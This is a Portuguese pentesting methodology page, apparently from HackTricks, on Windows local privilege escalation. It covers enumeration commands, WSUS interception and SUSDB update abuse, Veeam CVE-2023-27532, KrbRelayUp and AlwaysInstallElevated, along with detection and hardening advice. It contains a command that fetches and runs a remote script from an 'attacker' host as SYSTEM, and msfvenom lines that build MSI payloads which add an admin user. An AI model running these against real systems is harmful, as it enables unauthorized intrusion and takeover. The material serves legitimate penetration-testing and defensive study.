# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Escalonamento de privilégios locais no Windows

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Melhor ferramenta para procurar vetores de escalação de privilégios locais no Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Esta página reúne a metodologia geral de escalonamento de privilégios no Windows de vários guias fundamentais.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> O fluxo prático de enumeração também se baseia em workshops e listas de verificação da comunidade.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> O material histórico sobre ataques inclui a apresentação da DerbyCon sobre escalonamento de privilégios no Windows.<sup>[[5]](#references)</sup>

Para uma revisão concisa, use a [lista de verificação de escalonamento de privilégios locais](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Teoria inicial do Windows

### <span class="translation-source-anchor" id="access-tokens"></span>Tokens de acesso

**Se você não sabe o que são tokens de acesso do Windows, leia a página a seguir antes de continuar:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>Listas de controle de acesso (ACLs) – DACLs/SACLs/ACEs

**Consulte a página a seguir para saber mais sobre ACLs - DACLs/SACLs/ACEs:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Níveis de integridade

**Se você não sabe o que são níveis de integridade no Windows, leia a página a seguir antes de continuar:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Controles de segurança do Windows

Há vários recursos no Windows que podem **impedir que você enumere o sistema**, execute arquivos executáveis ou até mesmo **detectar suas atividades**. Você deve **ler** a **página** a seguir e **enumerar** todos esses **mecanismos** de **defesa** antes de iniciar a enumeração para escalonamento de privilégios:


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

O acesso físico também pode transformar uma edição offline da NVRAM UEFI em um ataque DMA durante a pré-inicialização e uma cadeia de aplicação de patches à memória `SYSTEM` do Windows:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Proteção de administrador / elevação silenciosa do UIAccess

Processos UIAccess iniciados por meio de `RAiLaunchAdminProcess` podem ser explorados para obter IL Alto sem avisos, quando as verificações de caminho seguro do AppInfo são contornadas. Consulte aqui o fluxo de trabalho dedicado para contornar o UIAccess/Proteção de administrador:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

A propagação pelo Registro de acessibilidade da Área de Trabalho Segura pode ser explorada para realizar uma gravação arbitrária no Registro como SYSTEM (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Versões recentes do Windows também introduziram um caminho de LPE por **SMB em porta arbitrária** , no qual uma autenticação NTLM local privilegiada é refletida por uma conexão TCP SMB reutilizada:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Informações do sistema

Para inventariar o sistema local a partir de uma sessão PowerShell existente, consulte [Enumeração do Windows com .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Estes exemplos complementam as verificações abaixo sem iniciar executáveis de enumeração separados.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Enumeração de informações da versão

Verifique se a versão do Windows tem alguma vulnerabilidade conhecida (verifique também os patches aplicados).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Explorações por versão

Este [site](https://msrc.microsoft.com/update-guide/vulnerability) é útil para pesquisar informações detalhadas sobre vulnerabilidades de segurança da Microsoft. Este banco de dados contém mais de 4.700 vulnerabilidades de segurança, mostrando a **enorme superfície de ataque** que um ambiente Windows apresenta.

**No sistema**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(O Winpeas inclui o Watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — inventaria a compilação do sistema operacional, as atualizações instaladas e possíveis avisos relevantes; verifique o produto exato e as atualizações substitutas antes de considerar um resultado aplicável.

Para uma exploração local específica da versão, verifique a **arquitetura do processo em execução** , bem como a arquitetura do sistema operacional. No Windows de 64 bits, um processo de 32 bits está sujeito ao [redirecionamento do sistema de arquivos WOW64](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` geralmente aponta para o diretório de sistema de 32 bits, enquanto `%windir%\Sysnative` dá a esse processo acesso ao diretório de sistema nativo. O alias não está disponível para um processo de 64 bits. Uma compilação do sistema operacional ou a suspeita de uma KB ausente não comprova a possibilidade de exploração; compare a compilação em execução, as atualizações instaladas ou substitutas, a arquitetura do processo, e os pré-requisitos da exploração com o [boletim de segurança da Microsoft](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) referente ao problema específico.

Para ver um exemplo de corrupção de memória em serviço, consulte os [deslocamentos do buffer de memória compartilhada MIDI controlados pelo cliente](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Os deslocamentos de pilha publicados se aplicam apenas à compilação testada; obter acesso como `LOCAL SERVICE` é diferente da etapa posterior [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) para obter `SYSTEM`.<sup>[[44]](#references)</sup>

**Localmente, com informações do sistema**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**Repositórios de exploits no GitHub:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Ambiente

Há credenciais ou informações úteis salvas nas variáveis de ambiente?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>Histórico do PowerShell

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Um [perfil do PowerShell](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) gravável é uma pista distinta de execução na inicialização; antes de considerá-lo uma via de escalação de privilégios, verifique se um usuário com mais privilégios realmente carrega esse perfil.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>Arquivos de transcrição do PowerShell

Você pode aprender a ativar isso em [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` é apenas um exemplo. A [política de transcrição do PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) normalmente grava na pasta Documentos de cada usuário, mas uma configuração de `OutputDirectory` ou `Start-Transcript -OutputDirectory` pode redirecionar os arquivos para uma pasta compartilhada ou oculta. Verifique o caminho de saída efetivo e as ACLs dos arquivos antes de examinar uma transcrição: ela pode conter argumentos e resultados de comandos, inclusive credenciais. Uma transcrição legível só é uma pista quando seu conteúdo revela uma identidade com privilégios elevados utilizável e essa identidade pode iniciar sessão no contexto relevante.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>Registro de módulos do PowerShell

Os detalhes das execuções do pipeline do PowerShell são registrados, abrangendo os comandos executados, as invocações de comandos e partes de scripts. No entanto, talvez não sejam capturados todos os detalhes da execução nem os resultados da saída.

Para habilitar isso, siga as instruções da seção "Arquivos de transcrição" da documentação, escolhendo **"Registro de módulos"** em vez de **"Transcrição do PowerShell"**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Para ver os últimos 15 eventos dos registros do PowerShell, você pode executar:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **Registro de blocos de script**

Um registro completo das atividades e de todo o conteúdo da execução do script é capturado, garantindo que cada bloco de código seja documentado enquanto é executado. Esse processo preserva uma trilha de auditoria abrangente de cada atividade, valiosa para perícias forenses e para analisar comportamentos maliciosos. Ao documentar todas as atividades no momento da execução, são fornecidas informações detalhadas sobre o processo.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Os eventos de registro do bloco de script podem ser encontrados no Visualizador de Eventos do Windows, no caminho: **Logs de Aplicativos e Serviços > Microsoft > Windows > PowerShell > Operacional**.\
Para ver os últimos 20 eventos, você pode usar:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Configurações da Internet

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Unidades

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

A orientação anterior resumiu o risco da seguinte forma:

Você pode comprometer o sistema se as atualizações não forem solicitadas usando http**S** , mas sim http.

Um endpoint WSUS HTTP é uma pista para investigar a interceptação de metadados de atualização. A exploração também depende de o cliente usar esse servidor WSUS, de um invasor conseguir interceptar ou controlar o tráfego e das políticas de confiança e instalação de atualizações do cliente. A URL, por si só, não comprova a execução de código. [A Microsoft recomenda TLS para os metadados do WSUS](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Comece verificando se a rede usa atualizações WSUS sem SSL, executando o seguinte no cmd:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Ou o seguinte no PowerShell:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Se você receber uma resposta como uma destas:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

E se `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` ou `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` for igual a `1`.

A declaração original sobre aplicabilidade era:

Então, **é explorável.** Se o último registro do Registro for igual a 0, a entrada do WSUS será ignorada.

Quando `UseWUServer` é `1`, o Windows Update usa o serviço de intranet configurado. Isso confirma um pré-requisito para a via de interceptação HTTP, mas não prova que seja possível interceptar o tráfego, aceitar atualizações maliciosas ou realizar uma instalação com privilégios elevados. Quando é `0`, essa política não seleciona esse endpoint WSUS configurado.

Para explorar essas vulnerabilidades, você pode usar ferramentas como: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus)- scripts de exploração armados para MiTM, que injetam atualizações «falsas» no tráfego WSUS sem SSL.

Leia a pesquisa aqui:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Leia o relatório completo aqui**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
Basicamente, esta é a falha explorada por este bug:

> Se tivermos a capacidade de modificar o proxy do nosso usuário local, e o Windows Update usar o proxy configurado nas definições do Internet Explorer, teremos então a capacidade de executar [PyWSUS](https://github.com/GoSecure/pywsus) localmente para interceptar o nosso próprio tráfego e executar código com privilégios elevados no nosso ativo.
>
> Além disso, como o serviço WSUS usa as definições do usuário atual, ele também usará o respetivo repositório de certificados. Se gerarmos um certificado autoassinado para o nome do host WSUS e o adicionarmos ao repositório de certificados do usuário atual, poderemos interceptar o tráfego WSUS tanto HTTP como HTTPS. O WSUS não usa mecanismos semelhantes ao HSTS para implementar uma validação de confiança no primeiro uso do certificado. Se o usuário confiar no certificado apresentado e este tiver o nome de host correto, o serviço o aceitará.

Você pode explorar esta vulnerabilidade usando a ferramenta [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (quando for disponibilizada).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Atualizações controladas pelo administrador do WSUS

Existe uma via separada quando a identidade atual pode **publicar e aprovar** atualizações em um servidor WSUS. Verifique a associação efetiva ao grupo `WSUS Administrators` do servidor e quaisquer permissões WSUS delegadas; em seguida, identifique o grupo de computadores cliente que receberia uma atualização aprovada. [A Microsoft exige privilégios de Administrador do WSUS para aprovar atualizações](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), e [documenta a relação de confiança para publicação](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): os clientes devem confiar no certificado de assinatura usado para o conteúdo publicado localmente. Confirme que a atualização candidata está assinada e é aceita, aplica-se ao alvo e é instalada em um contexto com mais privilégios antes de considerar isso uma via de escalonamento. Um valor HTTP de `WUServer` ou o nome de um grupo, por si só, não comprova essas condições.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Abuso de atualizações personalizadas do SUSDB: cargas úteis sem assinatura via `.txt`/`.esd`

Esta é uma falha de limite de confiança diferente da interceptação de uma conexão WSUS HTTP: o pré-requisito é ter acesso suficiente aos **procedimentos armazenados do banco de dados WSUS (`SUSDB`)** para publicar e aprovar uma atualização personalizada. Uma possível via de entrada é retransmitir uma conta de computador WSUS upstream para um servidor MSSQL separado que hospeda o `SUSDB`; o pré-requisito exato depende da implantação, portanto, primeiro enumere as permissões `EXECUTE`, em vez de presumir que há direitos de administrador SQL.<sup>[[38]](#references)[[39]](#references)</sup>

Para o caminho de ataque separado que retransmite a autenticação de clientes WSUS de HTTP/8530 para LDAP, SMB ou AD CS, consulte [Abusar do HTTP do WSUS para retransmissão NTLM](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Confirme a retransmissão para o banco de dados externo e as permissões de procedimento

Em implantações nas quais o WSUS usa um SQL Server externo, verifique primeiro se a conta do servidor WSUS pode se autenticar no banco de dados e se a retransmissão NTLM alcança esse ouvinte. A função SQL do servidor pode expor procedimentos de publicação de atualizações mesmo quando gravações diretas em tabelas são negadas; uma falha de `UPDATE` em `SUSDB` não demonstra que a publicação está bloqueada. Inspecione a identidade efetiva, a associação a funções e as permissões de procedimento em uma sessão SQL autorizada antes de tentar uma atualização personalizada.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

As definições atuais dos procedimentos e o arquivo `SoftwareDistributionPackage.xsd` instalado são úteis para reconstruir metadados de atualização válidos. Um pacote pai e seu conteúdo filho precisam, cada um, de `UpdateIdentity` (tipo de fragmento `1`), `LocalizedProperties` (`4`) e `ExtendedProperties` (`2`); capture o ID de revisão local retornado por cada chamada a `spImportUpdate` e mantenha consistentes a relação do pacote, os resumos criptográficos, o tamanho, a URL do conteúdo e a revisão. Este é um fluxo de trabalho de publicação com estado; portanto, uma única chamada bem-sucedida a um procedimento armazenado não comprova a execução do lado do cliente.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Crie, direcione e aprove a atualização

O fluxo de trabalho de atualização personalizada usa procedimentos legítimos do WSUS como uma API de publicação restrita. As transições de estado importantes são:<sup>[[38]](#references)</sup>

| Preparação | Procedimentos armazenados relevantes |
| --- | --- |
| Importar metadados da atualização | `spImportUpdate` |
| Armazenar fragmentos XML de pré-requisitos, localizados e estendidos | `spSaveXMLFragment` |
| Associar o resumo criptográfico do conteúdo à URL controlada pelo invasor | `spSetBatchURL` |
| Enumerar/criar um grupo de computadores e adicionar o cliente | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Aprovar a instalação para esse grupo | `spDeployUpdate` com `@actionID = 0` e `@isAssigned = 1` |

O nome do arquivo, os resumos criptográficos, o tamanho e o manipulador `CommandLineInstallation` devem estar de acordo nos metadados/fragmentos importados. Depois de atribuir a URL do conteúdo e o grupo de destino, a aprovação final é semelhante à seguinte; use identificadores novos de atualização, grupo e implantação, em vez de reutilizar os GUIDs do exemplo.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Desvio de assinatura baseado em extensão

Normalmente, o WSUS rejeita conteúdo executável arbitrário sem assinatura. Em `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll`, contudo, o caminho .NET `VerifyFile` define como falso o sinalizador de verificação de certificado quando o nome de arquivo fornecido termina em `.txt` ou `.esd`; `CheckCertificateSignature` é então ignorado sem antes comprovar que os bytes são texto ou uma imagem ESD legítima. Portanto, um PE inalterado chamado, por exemplo, `payload.exe.txt` pode passar pela verificação de conteúdo e, mais tarde, ser iniciado pelo manipulador de instalação de linha de comando da atualização. Isso é um bug de confusão de política/tipo, não uma falsificação de assinatura.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>Preparação e automação compatíveis com BITS

Chamar `spDeployUpdate` faz com que o WSUS busque o conteúdo registrado. A origem precisa atender às expectativas HTTP do BITS: uma URL acessível, por si só, não basta, pois a transferência usa um fluxo inicial de `HEAD`/`GET` e solicitações de intervalos de bytes. Um servidor sem suporte a Range gera o `EventId=364` de sincronização do WSUS, informando que o BITS exige o cabeçalho de protocolo Range.<sup>[[39]](#references)</sup>

A PoC de pesquisa [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) gera o SQL necessário para a cadeia de importação/fragmento/URL/grupo/implantação, inclui um cliente MSSQL modificado para executá-lo e fornece `BitsWebServer.py` para preparar o conteúdo. Uma invocação mínima em um laboratório autorizado é:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Execução autônoma e persistência por novas tentativas

A interação no lado do cliente depende da política. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, a opção `4 - Auto download and schedule install`, faz com que uma atualização aprovada seja baixada e instalada conforme o agendamento configurado, sem que o usuário precise selecioná-la manualmente. Nos testes, uma carga cuja atualização permanecia com falha/incompleta era oferecida novamente logo após o encerramento do processo de callback; assim, o comportamento de nova tentativa pode se tornar persistência por execução recorrente; isso é ruidoso porque o cliente exibe um estado de falha na atualização.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Pontos de detecção e reforço da segurança

Pontos úteis de investigação no servidor e no cliente derivados desta cadeia:<sup>[[39]](#references)</sup>

- Audite a execução em `SUSDB` de `spCreateTargetGroup`, `spSetBatchURL` e `spDeployUpdate`; investigue novos grupos de direcionamento, origens de conteúdo externas, cargas de atualização `.txt`/`.esd` e implantações realizadas por entidades inesperadas (especialmente contas que não sejam de computador).
- Examine `C:\Program Files\Update Services\LogFiles` em busca de `ContentSyncAgent`, `FileVerified`, do erro ortográfico `FileVerficationFailed` e de `EventId=364`; correlacione a verificação com a extensão da carga e a assinatura do conteúdo, em vez de confiar no sufixo.
- Procure instalações do Windows Update que falham/repetem tentativas continuamente e execuções de PE ou atividades inesperadas de processos filho/rede a partir de conteúdo com nomes `.txt` ou `.esd`.
- Exija Proteção Estendida para Autenticação no serviço de banco de dados, quando houver suporte, e restrinja o acesso à rede do banco de dados ao servidor WSUS e aos sistemas administrativos autorizados. Minimize e audite os direitos `EXECUTE` nos procedimentos de atualização personalizados.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Atualizadores automáticos de terceiros e IPC de agentes (elevação local de privilégios)

Muitos agentes corporativos expõem uma superfície IPC no localhost e um canal de atualização privilegiado. Se for possível induzir o processo de registro a usar um servidor controlado pelo invasor e o atualizador confiar em uma autoridade certificadora raiz fraudulenta ou em verificações fracas de assinatura, um usuário local poderá entregar um MSI malicioso que o serviço SYSTEM instalará. Veja aqui uma técnica generalizada (baseada na cadeia stAgentSvc da Netskope – CVE-2025-0309):


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTEM por TCP 9401)

A descrição original específica da versão e a nota de reconhecimento eram:

Veeam B&R < `11.0.1.1261` expõe um serviço localhost em **TCP/9401** que processa mensagens controladas por invasores, permitindo a execução de comandos arbitrários como **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Reconhecimento**: confirme o listener e a versão, por exemplo, com `netstat -ano | findstr 9401` e `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication e Cloud Connect usam um serviço central de backup em **TCP/9401 por padrão**. O [aviso da Veeam](https://www.veeam.com/kb4424) descreve a divulgação não autenticada de credenciais criptografadas do banco de dados de configuração dentro do perímetro da rede de backup; um PoC público separado demonstra um caminho de execução de comandos como **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> O serviço pode escutar além do localhost, portanto verifique seu endereço real e PID.

- **Reconhecimento**: confirme se TCP/9401 pertence a `Veeam.Backup.Service.exe`, depois inspecione o produto instalado e os metadados do patch. `netstat -ano | findstr 9401` e `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` são indícios, não uma verificação completa do patch.
- **Versões mínimas corrigidas**: a Veeam lista **11a build 11.0.1.1261 P20230227** e **12 build 12.0.0.1420 P20230223** como as primeiras versões corrigidas; as versões anteriores são afetadas. Uma versão de arquivo com quatro componentes, por si só, não permite distinguir uma build base sem patch de um patch posterior nesses mesmos números de build. Verifique o identificador do patch no [histórico de builds do fornecedor](https://www.veeam.com/kb2680) antes de considerar corrigida uma build de fronteira.
- **Exploração**: coloque um PoC como `VeeamHax.exe` junto com as DLLs necessárias da Veeam no mesmo diretório e, em seguida, acione uma carga útil SYSTEM pelo socket local:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

O serviço executa o comando como SYSTEM.

O PoC citado demonstra a execução de comandos como SYSTEM quando seus pré-requisitos adicionais são atendidos; o aviso do fornecedor descreve o problema de divulgação de credenciais.

## KrbRelayUp

A descrição original do ambiente padrão era:

Existe uma vulnerabilidade de **escalonamento local de privilégios** em ambientes de **domínio** Windows sob condições específicas. Essas condições incluem ambientes em que a **assinatura LDAP não é obrigatória,** os usuários têm direitos próprios que lhes permitem configurar a **Delegação Restrita Baseada em Recursos (RBCD),** e os usuários têm a capacidade de criar computadores no domínio. É importante observar que esses **requisitos** são atendidos pelas **configurações padrão**.

Um relay local de Kerberos pode levar de um logon com poucos privilégios a uma gravação privilegiada no diretório quando um servidor COM adequado se autentica e a identidade retransmitida tem direitos sobre o objeto de destino. A documentação do [KrbRelay](https://github.com/cube0x0/KrbRelay) descreve gravações LDAP tanto de RBCD quanto de `msDS-KeyCredentialLink` (credencial sombra); o KrbRelayUp automatiza alguns desses caminhos. Uma cadeia RBCD exige direitos de delegação aplicáveis e direitos sobre o objeto de destino, enquanto uma cadeia de credencial sombra exige direitos de gravação de chave de credencial e um KDC compatível com o caminho de autenticação por certificado. Nenhum dos caminhos decorre apenas da participação no domínio.

Verifique a política de [assinatura LDAP](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) e de [vinculação de canal LDAPS](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding) do DC em uso, a ACL do objeto da identidade retransmitida e os níveis de autenticação e representação da classe COM selecionada. O tipo de logon e o contexto de credenciais do chamador são importantes: uma sessão WinRM pode se comportar de modo diferente de um logon interativo ou com novas credenciais. O firewall, o roteamento OXID e as atualizações instaladas também podem alterar o resultado. Considere uma política permissiva ou uma ACL correspondente como algo a ser revisado; a enumeração passiva não deve acionar coerção COM, autenticação por relay nem gravações no diretório. Uma credencial sombra de conta de máquina pode levar a um tíquete de máquina e, somente se essa conta tiver os direitos de replicação de diretório necessários, a um caminho DCSync separado.

Encontre o **exploit em** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Para obter mais informações sobre o fluxo do ataque, consulte [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Se** esses 2 registros estiverem **habilitados** (o valor é **0x1**), os usuários com qualquer nível de privilégio poderão **instalar** (executar) arquivos `*.msi` como NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Payloads do Metasploit

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

